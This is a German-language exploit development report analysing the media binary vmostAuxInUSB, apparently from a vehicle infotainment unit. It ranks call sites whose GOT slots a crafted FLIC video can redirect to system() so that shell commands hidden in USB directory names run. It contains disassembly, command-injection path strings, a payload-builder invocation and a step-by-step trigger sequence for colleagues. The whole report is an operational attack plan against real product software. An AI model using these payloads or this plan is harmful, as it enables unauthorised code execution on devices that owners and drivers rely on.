# FLIC Argument-Site Analyse - vmostAuxInUSB (2026-12-26)

W2 / Shared Task `task-2`. No hardware was touched, no exploit code or installer
file was edited. All files written by this workstream are under
`research/flic-argsite-2026-12-26/`.

## 1. Ergebnis

Drei konkrete PLT/GOT-Call-Sites in `vmostAuxInUSB` sind statisch belegt; die
Argument-Herkunft ist jeweils bis zur Track-URL bzw. zum Track-Titel
zurueckverfolgt.

| Rang | Ziel | GOT / n | PLT | Call-Site(s) | r0 (Erstes Argument) | Trigger |
|---|---|---|---|---|---|---|
| 1 | `g_uri_unescape_string` | `0x1973ac` / 101 | `0xb3bf8` | `0xca1bc` in `buildCurrentPlayingDirectoryPath` | volle Track-URL als roher Pfad | naechster `playTrack` auf MSD-USB: Auto-Advance nach EOS oder erneutes Abspielen |
| 2 | `g_file_test` | `0x197238` / 8 | `0xb379c` | `0xc7744`, `0xc7778` in `restoreLumPlaylist` | Track-URL des LUM-Current-Tracks, roher Pfad | USB-Attach/Device-Ready mit passendem LUM-Eintrag, praktisch Replug |
| 3 | `g_utf8_validate` | `0x19792c` / 453 | `0xb4c78` | `0xcb46c`, `0xcb628`, `0xcb864`, `0x14d218`, `0x151744`, `0x15482c` | Titel (Next/Prev-Track), Verzeichnisname, Device-Label, Volume-Label | EOS-Metadatenreport, naechster `playTrack`, Replug |
| 4 | `g_free` | `0x197334` / 71 | `0xb3a90` | `0xca2ec`, `0xca640`, `0xc726c`, `0xc7ab4`, `0x151700`, `0x152a4c`, `0xc2ff0`, A4A-Sites | u.a. unescapete URL bzw. URL-Titel, Label, MD5-Hex, Audiofilter-Binaerdaten | mehrere Pfade; zu breit und mit Nicht-String-Freigaben vermischt |
| 5 | `g_str_has_prefix` | `0x1976d0` / 302 | `0xb4564` | `0x1528d8` in `CMsdDevice::onNewPartition` | Mount-Pfad `param_1.c_str()` | USB-Attach; Kontrolle ueber den Mount-Pfad unklar |
| 6 | `guess_and_convert_string_by_prio` | `0x19774c` / 333 | `0xb46d8` | `0x1516d4` in `decodeLabel` | rohes Device-/Volume-Label | Label-Extraktion beim Attach; Label-Laenge begrenzt |

**Empfehlung fuer W1:** Zuerst `g_uri_unescape_string@got` mit dem bestehenden
Resolver-Payload testen. Der Call-Site `0xca1bc` bekommt die volle, unveraenderte
Track-URL als `char *`, und der Pfad hat auf der ersten Wiedergabe bereits alle
anderen noetigen PLT-Slots aufgeloest. Als zweite, im Resolver konkurrenzaermere
Variante `g_file_test@got` mit Replug und LUM-Priming nehmen. `g_utf8_validate`
auf den Titel eines Nachbar-Tracks ist die beste Option, wenn das Kommando
beliebige Zeichen (auch `/`) enthalten soll und der Indexer die ID3-/Metadaten-
Titel vor EOS in die Playlist uebernimmt.

Der wichtigste offene Punkt ist nicht die Argument-Kontrolle, sondern die
Lazy-Binding-Reihenfolge: Nach dem FLIC-Schreiben sind `.dynamic`, `DT_SYMTAB`,
`DT_STRTAB`, `DT_JMPREL` und `DT_VERSYM` des Hauptbinaries veraendert. Jeder
noch nicht aufgeloeste PLT-Slot ausser dem gezielt armierten Slot kann den
Prozess vor dem Zielaufruf abbrechen. Fuer `vmostAuxInUSB` sind `--fill-relocs`
mit dem aktuellen Payload-Layout nicht moeglich (siehe Abschnitt 5).

## 2. Target und Methode

- Binary: `extract/afs_root/1410191851/app_fs/media/bin/vmostAuxInUSB`
- SHA-256: `98a9136fcab605cd4003358a9b48f691139a9a0c7458492c6887aac61311eb88`
- Groesse: 1.605.652 Bytes, ELF32 ARM, `ET_EXEC`, BuildID
  `1205a96c32edc452de20534ceb821592d467cdf0`, stripped, non-PIE.
- Analyse: Ghidra 12.2 und radare2 6.2.6 (`evidence/r2_xrefs.log`),
  `arm-linux-gnueabi-objdump` (`vmost_auxin.asm`), Decompilation der relevanten
  Funktionen unter `decompiled/`, `decompiled2/`, `decompiled3/`. Das
  Ghidra-Projekt wurde nach der Analyse entfernt; die Decompilate und Logs
  bleiben erhalten.
- Zusaetzliche Bibliotheken fuer die URL-Herkunft:
  `libauxin-mcm.so.0.0.1` (SHA-256
  `3ba14a269c1cb89867176bc12feea40cfcd2c81d09c9335f148c10db7d25586f`),
  `libauxin-generic.so.0.0.1` (SHA-256
  `d7e34669847a6040f3ac2286374432937840f0901dc608bb58129c5989811ec3`),
  `libauxin-player.so.0.0.1` (SHA-256
  `caa703d92feb897eb877285a4bc8583ee0dfc698b961170c25dfb5fe5d1675d0`).
- `vmostAuxInUSB` ist ein ARM-ET_EXEC; `.got`, `.dynamic`, `.data` und `.bss`
  haben feste Adressen. Es gibt keinen `GNU_RELRO`.

## 3. Kandidaten im Detail

### 3.1 Rang 1: `g_uri_unescape_string` in `buildCurrentPlayingDirectoryPath`

Adresse: `CSimAuxiliaryInput::buildCurrentPlayingDirectoryPath(CTrackInfo*)`
bei `0xc9a74`; GOT `0x1973ac`, PLT `0xb3bf8`, Relocation-Index `n=101`
(`(0x1973ac - 0x19720c - 12) / 4`). Es gibt genau zwei Aufrufe im Hauptbinary:

- `0xc71ac` in `restoreLumPlaylist` (Titel-Substring aus der URL, nicht ideal)
- `0xca1bc` in `buildCurrentPlayingDirectoryPath` (volle URL)

Disassembly des Zielaufrufs (`vmost_auxin.asm` um `0xca19c`):

```text
ca19c: ldr r0, [fp, #-164]      ; CTrackInfo*
ca1a0: bl  CTrackInfo::getURL() ; liefert const std::string& in r0
ca1ac: bl  std::string::c_str()
ca1b4: mov r0, r3
ca1b8: mov r1, #0
ca1bc: bl  g_uri_unescape_string@plt
```

Argument: `CTrackInfo::getURL().c_str()`, also die volle Track-URL. Vorher wird
im MSD-Zweig (Device-Typ 3) nur `regexMatch("/media/(.+)/.+", URL, vector)`
ausgewertet und ein `std::string`-Ausdruck kopiert; es findet kein Escaping und
keine Titel-Kuerzung statt.

Call-Graph:

```text
CSimAuxiliaryInput::playTrack(int, bool)                 0xc805c
  -> buildCurrentPlayingDirectoryPath(CTrackInfo*)       0xc8b9c -> 0xc9a74
       -> USB-Typ == 3 -> regexMatch("/media/(.+)/.+")
       -> g_uri_unescape_string(URL.c_str(), 0)          0xca1bc
```

`buildCurrentPlayingDirectoryPath` hat nur diesen einen Aufrufer (`playTrack`,
Call `0xc8b9c`; `r1` ist der Track). `playTrack` wird aus mehreren Pfaden
gerufen, insbesondere aus `MMOnFinishedPlayingTrack` (`0xbe8e8`, Call
`0xbebf0`). Der EOS-Ablauf ist:

```text
CMassStorageBackend::onEOS / CMultimediaPlayer::onPlaybackFinished
  (libauxin-player: 0x644c4, 0x22e98, 0x28df8)
  -> Signal an Main-Thread
  -> CSimAuxiliaryInput::MMOnFinishedPlayingTrack()      0xbe8e8
       -> CPlaylist::getNextEntry(...)                   0xbeb30
       -> reportNewTrackInfo(cur, prev, next)            0xbebe0
       -> playTrack(nextIdx, false)                      0xbebf0
            -> buildCurrentPlayingDirectoryPath(...)     0xc8b9c
                 -> g_uri_unescape_string(URL)           0xca1bc
```

`CPlaylist::getNextEntry` in `libauxin-generic.so.0.0.1` (Funktion `0x1e1a8`)
erhoeht den Index und setzt ihn bei `index >= size` auf 0
(`0x1e2ac`-`0x1e2bc`). Bei einer Playlist mit nur einem Track wird also
derselbe Track erneut an `playTrack` gegeben. Damit kann ein einzelnes
FLIC-File nach EOS automatisch den zweiten `playTrack`-Durchlauf ausloesen.

Bewertung:

- (a) Argument-Kontrolle: hoch. Die URL ist ein roher absoluter Pfad und kann
  ueber Verzeichnisnamen ein Shell-Kommando tragen. Der Aufruf findet vor dem
  Oeffnen/Decodieren des naechsten Tracks statt.
- (b) Zeitpunkt: automatisch nach EOS (oder durch erneutes Abspielen). Nicht
  schon beim ersten `playTrack`, weil das FLIC-Payload erst waehrend der
  Wiedergabe schreibt.
- (c) Konkurrenz: Der `buildCurrentPlayingDirectoryPath`-Pfad lief auf der
  ersten Wiedergabe bereits durch; seine PLT-Slots sind damit aufgeloest. Der
  armierte `g_uri_unescape_string`-Slot ist der einzige neu zu resolvende Slot
  in diesem Pfad. Risiko: `MMOnFinishedPlayingTrack`/`reportNewTrackInfo` laufen
  vorher und koennen selbst noch unaufgeloeste Slots verwenden (siehe
  Abschnitt 5).
- (d) Kommando-Traeger: Pfad/Verzeichnisnamen sind ausreichend; siehe
  Abschnitt 4. Kein Metadaten-Timing noetig.

### 3.2 Rang 2: `g_file_test` in `restoreLumPlaylist`

Adresse: `CSimAuxiliaryInput::restoreLumPlaylist(bool)` bei `0xc6374`;
GOT `0x197238`, PLT `0xb379c`, `n=8`. Es gibt genau zwei Aufrufe im gesamten
Hauptbinary, beide in dieser Funktion:

```text
c7720: ldr r0, [fp, #-132]     ; CTrackInfo*
c7728: bl  CTrackInfo::getURL()
c7734: bl  std::string::c_str()
c7740: mov r1, #1              ; G_FILE_TEST_EXISTS
c7744: bl  g_file_test@plt

c7754: ldr r0, [fp, #-132]
c775c: bl  CTrackInfo::getURL()
c7768: bl  std::string::c_str()
c7774: mov r1, #0x10           ; G_FILE_TEST_IS_REGULAR
c7778: bl  g_file_test@plt
```

Der Aufruf liegt im Zweig `usbDevice()->type() == 3` (MSD/CMsdDevice). Ein
MTP-Geraet (Typ 2) oder Apple (Typ 1) erreicht die `g_file_test`-Aufrufe nicht.
Bedingungen im Decompilat (`decompiled/000c6374.c`):

- LUM-Eintrag mit passender `DeviceID` und passendem `DeviceType` muss existieren
  (`this+0x1ba0` wird gesetzt).
- Die LUM-Playlist muss nicht NULL sein, der aktuelle Track muss per
  `CPlaylist::getEntry` gefunden werden.
- Erst dann: Device-Typ 3 -> `g_file_test(URL, EXISTS)`, danach ggf.
  `g_file_test(URL, IS_REGULAR)`.
- Kein Treffer/kein Track -> `autoplay(this)` und Rueckgabe 1 bzw. 2, ohne die
  `g_file_test`-Aufrufe.

Call-Graph:

```text
CMsdDevice::onDeviceLabelExtracted(const string&)       0x152bfc
  -> restoreLumPlaylist(false)                          0x152c38
       -> g_file_test(URL, EXISTS/IS_REGULAR)           0xc7744 / 0xc7778

CMsdDevice::onDeviceReady()                             0x152f68
  -> restoreLumPlaylist(true)                           0x153290
       -> g_file_test(URL, ...)                         0xc7744 / 0xc7778
```

Der Label-Callback ist `CDeviceManager::cb_device_label` (`0x150dd0`), der
zunaechst `decodeLabel` ruft und dann die virtuelle Methode auf
Vtable-Offset `0x14` (`CMsdDevice::onDeviceLabelExtracted`) aufruft. Der
D-Bus-Callback `cb_device_label_update` (`0x1510c0`) ruft dagegen
`CMsdDevice::onDeviceLabelUpdated` (`0x152868`), das *nicht* in
`restoreLumPlaylist` fuehrt.

LUM-Persistenz:

- `CDeviceManager::on_device_attached` (`0x14ea98`) ruft bei der Initialisierung
  `loadLumDataFromPersistentStorage` (`0x14f5b4` aufrufend). Die LUM-Daten
  werden in bis zu vier `CLastUserModeData`-Eintraege geladen.
- `CAbstractDevice::onDeviceRemoved` (`0x14ded0`) ruft
  `saveLumPlaystate` (`0x14df9c`) und `saveLumPlaylist` (`0x14dfe0`).
  Damit wird beim Abziehen des USB-Sticks der aktuelle Track/Playlist-Zustand
  gespeichert.
- Beim erneuten Einstecken wird `restoreLumPlaylist` erneut aus den genannten
  CMsdDevice-Methoden aufgerufen. Wenn `DeviceID` und Typ passen, erreicht der
  Ablauf die `g_file_test`-Calls. Der Stick muss also im selben
  `vmostAuxInUSB`-Prozess bleiben; ein Dienst-Neustart wuerde die GOT-Armierung
  verlieren.

Bewertung:

- (a) Argument-Kontrolle: hoch (volle Track-URL, roher Pfad, wie bei 3.1).
- (b) Zeitpunkt: nicht beim ersten Abspielen, sondern erst beim naechsten
  Attach/Ready des gleichen Sticks (Replug). Braucht LUM-Priming.
- (c) Konkurrenz: Der groesste Teil des Attach-Pfads lief schon beim ersten
  Einstecken. Allerdings fuehrt der LUM-Zweig, der erst mit passendem Eintrag
  aktiv wird, vor `g_file_test` weitere PLT-Aufrufe aus, z.B.
  `CPlaylist::setLUMplaylist` (`n=320`, Call `0xc7488`) und
  `CPlaylist::getEntry(string, ...)` (`n=445`, Call `0xc7584`). Wenn diese
  Slots vorher nie aufgerufen wurden, kann der Prozess vor `g_file_test`
  abbrechen. Ein vorgelagerter LUM-Restore-Zyklus (LUM bereits vorhanden)
  reduziert dieses Risiko.
- (d) Kommando-Traeger: derselbe Pfad-Trick wie bei 3.1; die Datei muss beim
  Replug nicht mehr fuer `g_file_test` existieren, weil der Aufruf durch
  `system` ersetzt wird, aber der Pfad muss als URL in der LUM-Playlist stehen.

### 3.3 Rang 3: `g_utf8_validate` (Titel, Verzeichnisname, Label)

GOT `0x19792c`, PLT `0xb4c78`, `n=453`. Sechs Aufrufe in fuenf Funktionen
(radare2 und Ghidra stimmen ueberein):

| Call-Site | Funktion | r0 |
|---|---|---|
| `0xcb46c` | `reportNewTrackInfo` (Next-Track-Parameter) | `title.c_str()` des Next-Tracks |
| `0xcb628` | `reportNewTrackInfo` (Prev-Track-Parameter) | `title.c_str()` des Prev-Tracks |
| `0xcb864` | `writeCurrentPlayingDirectoryPath` | `c_str()` eines uebergebenen Verzeichnis-/Anzeigenamens |
| `0x14d218` | `CAbstractDevice::onDeviceReady` | Device-Label `this+0xc` (aus `decodeLabel`) |
| `0x151744` | `CDeviceManager::decodeLabel` | rohes Label vor der Konvertierung |
| `0x15482c` | `CAppleDevice::onDeviceNotSupported` | Apple-spezifisch, nicht USB-MSD |

Disassembly-Ausschnitt `reportNewTrackInfo`:

```text
cb444: ldr r0, [fp, ...]        ; CTrackInfo* next/prev
cb44c: bl  CTrackInfo::getTitle()
cb454: bl  std::string::c_str()
cb458: mov r0, r3
cb45c: mvn r1, #0               ; -1
cb460: mov r2, #0
cb46c: bl  g_utf8_validate@plt
```

`reportNewTrackInfo` wird aus `MMOnFinishedPlayingTrack` unmittelbar vor
`playTrack(nextIdx)` aufgerufen. Bei einer Ein-Track-Playlist liefern
`getPrevEntry` und `getNextEntry` jeweils Index 0; damit sind Prev- und
Next-Track derselbe Track, und dessen Titel wird zweimal an
`g_utf8_validate` uebergeben. Fuer einen Mehr-Track-Fall koennen Next/Prev
eigene Dateien sein.

Bewertung:

- (a) Argument-Kontrolle: mittel bis hoch. Der Titel kann aus ID3-/MP4-Metadaten
  stammen und dann beliebige Zeichen inklusive `/` enthalten; das ist der beste
  Traeger fuer ein frei formuliertes Shell-Kommando. Wenn die Metadaten noch
  nicht extrahiert sind, ist der Titel der Dateiname/Anzeigename (ohne `/`).
- (b) Zeitpunkt: `reportNewTrackInfo` laeuft direkt nach EOS, noch vor dem
  zweiten `playTrack`. Damit potenziell frueher als 3.1. `writeCurrentPlaying
  DirectoryPath` laeuft dagegen schon beim ersten `playTrack` (vor dem
  FLIC-Schreiben) und erst wieder beim naechsten `playTrack`.
- (c) Konkurrenz: sechs Call-Sites; im EOS-Pfad ist der Aufruf zwar erwartbar,
  aber der erste `g_utf8_validate`-Aufruf nach dem Patch koennte auch aus einem
  Label-/UI-Pfad kommen. `g_utf8_validate` ist ausserdem schon beim ersten Attach
  (`decodeLabel`/`onDeviceReady`) und beim ersten `playTrack`
  (`writeCurrentPlayingDirectoryPath`) aufgeloest; das schuetzt andere Aufrufe,
  macht aber den armierten Slot selbst zum Ziel.
- (d) Metadaten sind besser als der Dateiname, wenn man beliebige Zeichen
  braucht. Voraussetzung ist, dass der Indexer die Tags vor EOS in die
  `CTrackInfo`-Titel schreibt. Fuer das FLIC-File selbst ist das ungewiss; ein
  benachbarter MP3-Track mit ID3-Titel ist der saubere Weg.

### 3.4 Rang 4: `g_free`

GOT `0x197334`, PLT `0xb3a90`, `n=71`. Sechs direkte Aufrufe, dazu die
`RaiiHandle`-Destruktoren:

| Call-Site | Funktion | r0 |
|---|---|---|
| `0xca2ec`, `0xca640` | `buildCurrentPlayingDirectoryPath` | RaiiHandle-Destruktoren; `0xca2ec` ist der Cleanup-Pfad (Handle meist NULL), `0xca640` gibt die unescapete Track-URL frei |
| `0xc726c`, `0xc7ab4` | `restoreLumPlaylist` | unescapeter Titel-Substring aus der Track-URL |
| `0x151700` | `decodeLabel` | konvertiertes Volume-Label |
| `0x152a4c` | `CMsdDevice::onNewPartition` | MD5-Hex-String des Mount-Pfads |
| `0xc2ff0` | `loadLumDataFromPersistentStorage` | Audiofilter-Binaerdaten |
| `0xeafe4` | `RaiiHandle<char, void, &g_free>::~RaiiHandle` | generischer GWT-Pointer, von diversen Aufrufern |
| `0x109458`, `0x10dba4` | A4A-Handler | Apple-Accessory-Daten |

Bewertung: Das Argument kann zwar im `buildCurrentPlayingDirectoryPath`
die URL sein, aber `g_free` wird im gesamten Prozess haeufig und mit
Nicht-String-Zeigern aufgerufen. Die Wahrscheinlichkeit, dass nach dem
Patch zuerst ein anderer `g_free`-Aufruf mit einem Binaer-/Hex-Pointer
erfolgt, ist deutlich hoeher als bei 3.1/3.2. Nur als Notfalloption.

### 3.5 Weitere geprueft und verworfen

- `g_str_has_prefix` (`0x1976d0`, `n=302`): einziger Aufruf `0x1528d8` in
  `CMsdDevice::onNewPartition` mit `param_1.c_str()` (Mount-Pfad). Der Mount-Pfad
  kommt aus D-Bus (`on_device_attached`, Argument 3) und wird nicht in
  `vmostAuxInUSB` gebildet. Ob er ein Volume-Label enthaelt, ist offen. Trigger
  waere Attach/Replug.
- `guess_and_convert_string_by_prio` (`0x19774c`, `n=333`): Aufruf `0x1516d4` in
  `decodeLabel` mit dem rohen Label; FAT-Labels sind typischerweise auf 11
  Zeichen begrenzt und stehen nicht in direktem Zusammenhang mit Track-URLs.
- `strlen` (`0x197650`, `n=270`): nur zwei Aufrufe im Hauptbinary:
  `hmi_strlen` (`0xe0e7c`) und `std::char_traits<char>::length` (`0x151fac`,
  aufgerufen aus `std::operator+` `0x155718`). Kein direkter URL-/Titel-Aufruf.
- `strcmp` (33 Call-Sites): ueberwiegend Boost-`functor_manager`-Code mit
  statischen Strings; keine Track-Daten.
- `strtol` (3 Call-Sites in `onAuxIn_GetRelativeObjectPosition_startResultAck`):
  Argument ist ein Service-String der HMI, nicht die USB-Datei.
- `sscanf` (1 Call-Site, `initVmostDispatcher`): Initialisierung, statisches
  Format.
- `g_log`, `g_print`, `g_set_error`, `g_return_if_fail_warning`,
  `g_compute_checksum_for_data`, `g_intern_static_string`: statische
  Format-/Domain-Strings oder Nicht-String-Erstargumente; kein
  angreiferkontrollierter Pfad.
- `g_value_get_string` (D-Bus Callbacks): Erstes Argument ist eine `GValue`,
  kein String.
- `hmi_strcmp`/`hmi_strlen` (Wide-Char): Erstes Argument ist `wchar_t *`; ein
  `system`-Aufruf wuerde die UTF-16LE-Bytes als Kommando interpretieren und
  nach dem ersten ASCII-Zeichen an der Nullbyte-Grenze abbrechen. Nicht
  praktikabel.
- `toWString(char const*)`: nur aus `init`, `onDeviceStateChanged` und
  `resetA4AState`, jeweils mit statischen Strings.
- `unescapeUdev(std::string const&)`: Erstes Argument ist ein
  `std::string`-Objekt, nicht der Zeichenpuffer.
- `CTrackInfo::getURL`/`getTitle`/`setURL`/`setTitle`, `std::string`-Methoden
  und `regexMatch`: Erstes Argument ist ein Objekt-/`this`-Pointer, nicht der
  Kommando-String.
- `g_file_test`/`g_uri_unescape_string`-Aufrufe in `libauxin-mcm` oder anderen
  Shared Libraries sind fuer den Main-Binary-Resolver irrelevant, weil sich die
  manipulierten `.dynamic`-Tabellen nur auf das Hauptbinary beziehen.

## 4. URL-Format, Pfad-Kommando und Mount-Pfad

### 4.1 Track-URL ist ein roher Pfad

Beleg in `libauxin-mcm.so.0.0.1`:
`CMediaContentManager::RetrievePlaylistFromBrowseSync(std::string const&, int,
CPlaylist*&, bool)` bei `0x843c4` baut den Pfad fuer jeden
`g_dir_read_name`-Eintrag:

```text
846f8: std::string(path_copy, dirPath)
8470c: append(dirPath, "/", 1)
84718: std::string(fullPath, path_copy)
84728: strlen(d_name)
84734: fullPath.append(d_name, strlen(d_name))
845e0: std::string(url_copy, fullPath)      ; sp+0x50
848e4: CTrackInfo::setURL(url_copy)          ; Video-Pfad
8499c: CTrackInfo::setURL(url_copy)          ; Audio-Pfad
```

Es wird kein `file://`-Praefix gesetzt und keine Prozentkodierung angewandt;
der Pfad besteht aus `dirPath + "/" + d_name`. Die Strings in
`libauxin-mcm` (`file://`, `Added '%s/%s'`) gehoeren zu anderen
GStreamer-/Metadata-Pfaden. Fuer den Browse-Pfad, aus dem die USB-Playlist
entsteht, ist die URL ein roher absoluter Pfad.

Einschraenkung: Der Hauptbinary-Code ruft an anderen Stellen
`g_uri_unescape_string(URL)` auf, was auf moegliche kodierte URLs aus anderen
Quellen hindeutet. Fuer den hier relevanten Browse-Pfad ist die Erzeugung
roh; auf der Bench sollte trotzdem geprueft werden, dass der Indexer die
URL eines Dateinamens mit `;`/`$`/`{`/`}`/`#` unveraendert speichert und dass
die Datei unter diesem Pfad gelistet und abspielbar ist.

### 4.2 Kommando im Pfad

FAT/VFAT-Long-Filenames verbieten `"`, `*`, `/`, `:`, `<`, `>`, `?`, `\`, `|`
sowie Steuerzeichen. Erlaubt sind u.a. `;`, `$`, `{`, `}`, `(`, `)`, `#`, `&`,
`'`, `+`, `,`, `@`, `%` und Leerzeichen (nicht am Namensende). Slashes sind
als Pfadtrenner im URL-String vorhanden und werden von `/bin/sh` als
Kommando-Trenner innerhalb von Argumenten bzw. als Pfadzeichen gesehen.

Beispiel mit bekanntem Mount-Namen (`/media/usb0`):

```text
USB-Wurzel:  x.sh
Pfad der FLIC-Datei:
/media/usb0/a;sh${IFS}/media/usb0/x.sh;#/p/p.mp4
```

Das ist ein gueltiger Pfad mit den Verzeichniskomponenten
`a;sh${IFS}`, `media`, `usb0`, `x.sh;#`, `p` und der Datei `p.mp4`.
`system(URL)` fuehrt `/bin/sh -c` auf diesen String aus:

```text
/media/usb0/a
; sh /media/usb0/x.sh
; # /p/p.mp4 (Kommentar)
```

Der erste Pfad existiert nicht und schlaegt fehl; danach wird `x.sh` am
USB-Root per `sh` gestartet. `x.sh` muss nicht ausfuehrbar sein (Aufruf ueber
`sh`). Die Syntax wurde lokal mit `dash -n` geprueft (`evidence/facts.txt`).

Wenn der Mount-Name zur Build-Zeit nicht feststeht, kann das Kommando den
Mount-Pfad selbst suchen:

```text
/media/<mount>/a;for d in $(ls${IFS}/media);do sh${IFS}/media/$d/x.sh;done;#/p/p.mp4
```

Die zugehoerigen Verzeichnis-Komponenten auf dem Stick sind:
`a;for d in $(ls${IFS}`, `media);do sh${IFS}`, `media`, `$d`,
`x.sh;done;#`, `p`; die Datei ist `p.mp4`. Der Shell-Parser akzeptiert den
String (`sh -n`), weil vor jedem `/` kein Leerzeichen steht; Leerzeichen
innerhalb der Komponenten sind erlaubt. Wichtig: `in${IFS}` ohne Leerzeichen
scheitert (getestet); das literale Leerzeichen in `for d in $(...)` muss in
der Komponente bleiben. `x.sh` liegt wieder im USB-Wurzelverzeichnis.

Ein Mount-Name wird im Hauptbinary nicht gebildet; er kommt aus dem D-Bus-
Callback `on_device_attached` (`GValueArray`-Index 3, `local_2c`). Die
udev-Regel `99-usb-mass-storage.rules` kommentiert den Mount aus:
"we do it manually now, from inside the CEConn". Der genaue Name
(`/media/<label>` oder `/media/usb0` etc.) ist daher auf der Bench zu
ermitteln. Der Code verlangt lediglich, dass die URL mit `/media/` beginnt
(`g_str_has_prefix` in `CMsdDevice::onNewPartition`; Regex
`/media/(.+)/.+` in `buildCurrentPlayingDirectoryPath`).

### 4.3 `system()`-Rueckgabewerte

- Bei `g_uri_unescape_string` erwartet der Aufrufer einen `char *` als
  Rueckgabe. `system()` liefert einen Exit-Status. Bei Erfolg (`0`) ist das
  `NULL`; der Code nimmt den Fallback-Zweig und laeuft weiter. Bei einem
  Fehlerstatus ungleich 0 wird der Integer als Zeiger behandelt und
  wahrscheinlich dereferenziert -> Crash. Das Skript `x.sh` muss daher mit
  Status 0 enden (`exit 0`).
- Bei `g_file_test` ist der Rueckgabewert ein Bool. Ein Erfolgs-Exit 0 wird
  als "Datei existiert nicht" gewertet; das ist unkritisch. Bei Fehlerstatus
  ungleich 0 wird der zweite `g_file_test`-Aufruf ebenfalls zu `system(URL)`;
  das Kommando kann also zweimal laufen. `x.sh` sollte idempotent sein.

## 5. Resolver-/Lazy-Binding-Rahmen

Fakten aus `evidence/facts.txt` und `evidence/r2_xrefs.log`:

- `.rel.plt` hat 465 Eintraege (`PLTRELSZ = 3720`), `DT_PLTGOT = 0x19720c`.
- Schreibbares LOAD-Segment: `0x197000..0x19892c` (Groesse `0x192c`).
- `_writable_scratch` liefert `0x198940..0x199000` (`0x6c0` Bytes); das ist
  der freie Bereich nach `.bss` bis zum Seitenende.
- `--fill-relocs` mit dem aktuellen Generator bricht fuer alle drei Ziele ab:

```text
error: scratch 0x198940..0x1997ea exceeds RW page end 0x199000;
       chain max index 0, relocs 465
```

- Ohne `--fill-relocs` wird nur der armierte Slot (Index `n`) einen gueltigen
  Fake-Relocation-Eintrag haben. Andere noch nicht aufgeloeste Slots lesen
  Nullen oder Symtab-/Strtab-Bytes als Relocation; das endet typischerweise in
  einem `ld.so`-Abbruch, bevor der Zielaufruf erreicht wird.

Konsequenz fuer die Kandidaten:

- Der armierte Slot selbst funktioniert unabhaengig davon, ob er vorher
  aufgeloest wurde: Das Schreiben setzt den GOT-Slot auf PLT0; der Resolver
  findet am Index `n` den Fake-Eintrag mit Symbol 0 (`__libc_system`) und ruft
  `system` mit dem urspruenglichen r0 des Call-Sites auf.
- Alle PLT-Slots, die nach dem FLIC-Schreiben bis zum Zielaufruf durchlaufen
  werden, muessen bereits aufgeloest sein (oder selbst einen gueltigen
  Fake-Eintrag haben).
- Fuer Kandidat 1 (`g_uri_unescape_string`, `n=101`): `buildCurrentPlaying
  DirectoryPath` lief beim ersten `playTrack` komplett, bevor das FLIC-Payload
  schrieb; alle seine PLT-Slots sind damit aufgeloest. Auf dem zweiten
  `playTrack` ist nur der armierte Slot offen. Zwischen Patch und zweitem
  `playTrack` liegt aber `MMOnFinishedPlayingTrack` -> `reportNewTrackInfo`.
  Dort koennen erstmals aufgerufene Slots liegen, z.B. `CTrackInfo::getTitle`
  (`n=167`), `TString`-/`UTF8ToUnicode`-Aufrufe, `CAuxIn_NextTrackPosition`-
  Setter, `CPlaylist::getNextEntry` (`n=255`), `getPrevEntry` (`n=110`). Ob
  diese schon durch fruehere HMI-Abfragen aufgeloest sind, ist vom
  Bedienablauf abhaengig und muss auf der Bench oder in einem passenden
  Laufzeit-Harness geprueft werden. Ein "Pre-Warm" (vor dem Exploit-Play
  wenigstens einmal Next-/Prev-Track-Information abfragen und/oder einen
  anderen Track kurz abspielen) reduziert das Risiko.
- Fuer Kandidat 2 (`g_file_test`, `n=8`): Beim ersten Attach lief
  `restoreLumPlaylist` ohne passenden LUM-Eintrag und kehrte vor den
  `g_file_test`-Calls zurueck. Beim Replug mit passendem LUM-Eintrag werden
  vor `g_file_test` zusaetzliche Zweige erstmals ausgefuehrt, u.a.
  `CPlaylist::setLUMplaylist` (`n=320`, `0xc7488`) und
  `CPlaylist::getEntry(string, ...)` (`n=445`, `0xc7584`). Diese koennen
  unaufgeloest sein, obwohl der Attach-Pfad selbst schon lief. Ein vorheriger
  LUM-Zyklus (Stick war bereits mit gueltigem LUM-Eintrag eingesteckt) loest
  sie auf. Auch der EOS-Pfad kann nach dem Patch vor dem Replug
  `reportNewTrackInfo` ausloesen, wenn das FLIC-File bis zum Ende laeuft;
  gegebenenfalls den Stick waehrend der Wiedergabe abziehen oder den
  EOS-Pfad vorher durchspielen.
- Fuer Kandidat 3 (`g_utf8_validate`, `n=453`): Der Index liegt sehr hoch.
  Wenn der Generator so erweitert wird, dass er nur die Slots ab `n` bis 464
  fuellt (12 Eintraege, 96 Bytes), passt das in den Scratch-Bereich. Damit
  waeren alle Slots mit Index >= 453 abgesichert; Slots < 453 muessen resolved
  sein. Ein generelles `--fill-relocs` bleibt wegen 465 Eintraegen
  (`3720` Bytes) unmoeglich, solange keine groessere schreibbare Flaeche
  gefunden wird.
- Alternative fuer W1: Wenn ein Argument-Gadget genutzt wird, das r0 auf
  einen festen Kommando-Puffer setzt, kann der Ziel-Slot auch eine hohe
  Resolver-ID haben; die hier gefundenen Call-Sites liefern dagegen das
  Argument bereits nativ.

Die bestehenden Resolver-Payloads lassen sich mit dem aktuellen
`exploit/flic_stock/flic_stock.py` fuer alle drei Ziele bauen
(`evidence/recheck_g_uri_unescape_string.flx`,
`evidence/recheck_g_file_test.flx`, `evidence/recheck_g_utf8_validate.flx`,
jeweils 6966 Bytes, 300 Pre-Frames). Ein vollstaendiger Lauf von
`vmostAuxInUSB` unter qemu wurde hier nicht gebaut, weil dafuer D-Bus/ceconn,
die GStreamer-Plugins und die Geraete-Signale noetig sind; die qemu-Resolver-
Tests liegen bei W1.

## 6. Empfehlung und Trigger-Sequenz fuer W1

### Plan A (bevorzugt): `g_uri_unescape_string` mit Auto-Advance

1. `x.sh` auf das USB-Root legen; die FLIC-Datei in einen Pfad mit dem
   Kommandostring in Verzeichnisnamen legen, z.B.
   `/media/usb0/a;sh${IFS}/media/usb0/x.sh;#/p/p.mp4` (Mount-Namen anpassen;
   alternative generische Variante in 4.2).
2. Payload bauen:
   `flic_stock.py --out ... --pre-frames 300 resolver --main vmostAuxInUSB
   --arm-symbol g_uri_unescape_string --symbol __libc_system`.
3. Datei im Medienbrowser auswaehlen und abspielen.
4. FLIC-Decoder verarbeitet den Payload-Frame waehrend der Wiedergabe; er
   schreibt Symtab/Strtab/Reloc, biegt `.dynamic` um und setzt
   `g_uri_unescape_string@got` auf PLT0.
5. Datei laeuft bis EOS. `CMassStorageBackend::onEOS` /
   `CMultimediaPlayer` melden das Ende; `MMOnFinishedPlayingTrack` ruft
   `reportNewTrackInfo` und danach `playTrack(next)`.
